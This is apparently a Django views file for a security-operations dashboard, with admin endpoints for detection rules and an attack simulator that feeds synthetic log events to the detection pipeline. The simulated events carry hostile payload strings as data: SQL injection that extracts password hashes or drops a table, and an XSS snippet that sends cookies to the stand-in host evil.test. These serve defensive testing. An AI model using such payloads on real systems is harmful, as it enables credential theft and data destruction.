import json
import random
import uuid
from datetime import datetime, timezone

from django.contrib.auth import get_user_model
from rest_framework import generics, status
from rest_framework.response import Response
from rest_framework.views import APIView

from apps.accounts.permissions import IsAdmin
from apps.detection.anomaly import evaluate_anomaly_spike
from apps.detection.models import DetectionRule
from apps.detection.serializers import DetectionRuleSerializer, SimulatorModeSerializer
from apps.ingestion.geoip import CURATED_GEO_IP_MAP
from apps.ingestion.redis_client import get_redis
from apps.ingestion.tasks import process_single_log_sync

User = get_user_model()
SIMULATOR_STATE_KEY = "soc:simulator:state"


class AdminRuleListCreateView(generics.ListCreateAPIView):
    """Admin-only list and creation of threat detection rules."""

    queryset = DetectionRule.objects.select_related("created_by").all()
    serializer_class = DetectionRuleSerializer
    permission_classes = [IsAdmin]
    pagination_class = None

    def perform_create(self, serializer):
        serializer.save(created_by=self.request.user)


class AdminRuleDetailView(generics.RetrieveUpdateDestroyAPIView):
    """Admin-only update, toggle, or deletion of a detection rule."""

    queryset = DetectionRule.objects.select_related("created_by").all()
    serializer_class = DetectionRuleSerializer
    permission_classes = [IsAdmin]


def _pick_target_system() -> tuple[str, str]:
    end_users = list(
        User.objects.filter(role=User.Role.USER, is_active=True).values_list(
            "system_id", "username"
        )
    )
    if end_users:
        sys_id, uname = random.choice(end_users)
        return sys_id or f"sys-{uname.lower()}", uname
    return "sys-user1", "user1"


def _generate_immediate_burst(attack_type: str | None = None) -> int:
    """Generate and ingest an immediate burst of attack events for live demo responsiveness."""
    ips = list(CURATED_GEO_IP_MAP.items())
    ip, geo = random.choice(ips)
    system_id, owner_username = _pick_target_system()
    events: list[dict] = []
    now_iso = datetime.now(timezone.utc).isoformat()

    if attack_type == "SQLI":
        for _ in range(4):
            events.append(
                {
                    "event_id": str(uuid.uuid4()),
                    "timestamp": now_iso,
                    "source_ip": ip,
                    "target_endpoint": "/api/v1/orders/lookup",
                    "target_port": 443,
                    "attack_type": "SQLI",
                    "severity": "CRITICAL",
                    "payload_snippet": "' UNION SELECT username, password_hash FROM accounts_user --",
                    "http_method": "POST",
                    "status_code": 400,
                    "geo": geo,
                    "system_id": system_id,
                    "owner_username": owner_username,
                }
            )
    elif attack_type == "XSS":
        for _ in range(4):
            events.append(
                {
                    "event_id": str(uuid.uuid4()),
                    "timestamp": now_iso,
                    "source_ip": ip,
                    "target_endpoint": "/api/v1/comments",
                    "target_port": 443,
                    "attack_type": "XSS",
                    "severity": "HIGH",
                    "payload_snippet": '<img src=x onerror=fetch("https://evil.test/?c="+document.cookie)>',
                    "http_method": "POST",
                    "status_code": 403,
                    "geo": geo,
                    "system_id": system_id,
                    "owner_username": owner_username,
                }
            )
    elif attack_type == "PORT_SCAN":
        for port in random.sample(range(20, 1024), 12):
            events.append(
                {
                    "event_id": str(uuid.uuid4()),
                    "timestamp": now_iso,
                    "source_ip": ip,
                    "target_endpoint": f"tcp://{port}",
                    "target_port": port,
                    "attack_type": "PORT_SCAN",
                    "severity": "MEDIUM",
                    "payload_snippet": f"SYN probe detected on TCP port {port}",
                    "http_method": "TCP",
                    "status_code": 0,
                    "geo": geo,
                    "system_id": system_id,
                    "owner_username": owner_username,
                }
            )
    else:
        # Coordinated spike: brute force + SQLi + anomaly volume
        for _ in range(8):
            events.append(
                {
                    "event_id": str(uuid.uuid4()),
                    "timestamp": now_iso,
                    "source_ip": ip,
                    "target_endpoint": "/api/v1/auth/login",
                    "target_port": 443,
                    "attack_type": "BRUTE_FORCE",
                    "severity": "MEDIUM",
                    "payload_snippet": f"Failed login attempt for user '{owner_username}'",
                    "http_method": "POST",
                    "status_code": 401,
                    "geo": geo,
                    "system_id": system_id,
                    "owner_username": owner_username,
                }
            )
        ip2, geo2 = random.choice(ips)
        system_id2, owner_username2 = _pick_target_system()
        for _ in range(3):
            events.append(
                {
                    "event_id": str(uuid.uuid4()),
                    "timestamp": now_iso,
                    "source_ip": ip2,
                    "target_endpoint": "/api/v1/auth/login",
                    "target_port": 443,
                    "attack_type": "SQLI",
                    "severity": "CRITICAL",
                    "payload_snippet": "1; DROP TABLE users; --",
                    "http_method": "POST",
                    "status_code": 400,
                    "geo": geo2,
                    "system_id": system_id2,
                    "owner_username": owner_username2,
                }
            )

    for ev in events:
        process_single_log_sync(ev)

    evaluate_anomaly_spike()
    return len(events)


class AdminSimulatorModeView(APIView):
    """Admin-only endpoint to get/set attack simulator mode and trigger live bursts."""

    permission_classes = [IsAdmin]

    def get(self, request):
        state = {"mode": "normal", "attack_type": None}
        try:
            raw = get_redis().get(SIMULATOR_STATE_KEY)
            if raw:
                state = json.loads(raw)
        except Exception:
            pass
        return Response(state)

    def post(self, request):
        serializer = SimulatorModeSerializer(data=request.data)
        serializer.is_valid(raise_exception=True)
        data = serializer.validated_data

        state = {
            "mode": data["mode"],
            "attack_type": data.get("attack_type"),
        }
        try:
            get_redis().set(SIMULATOR_STATE_KEY, json.dumps(state))
        except Exception:
            pass

        burst_count = 0
        if data.get("trigger_burst"):
            burst_count = _generate_immediate_burst(data.get("attack_type"))

        return Response(
            {**state, "burst_events_ingested": burst_count},
            status=status.HTTP_200_OK,
        )
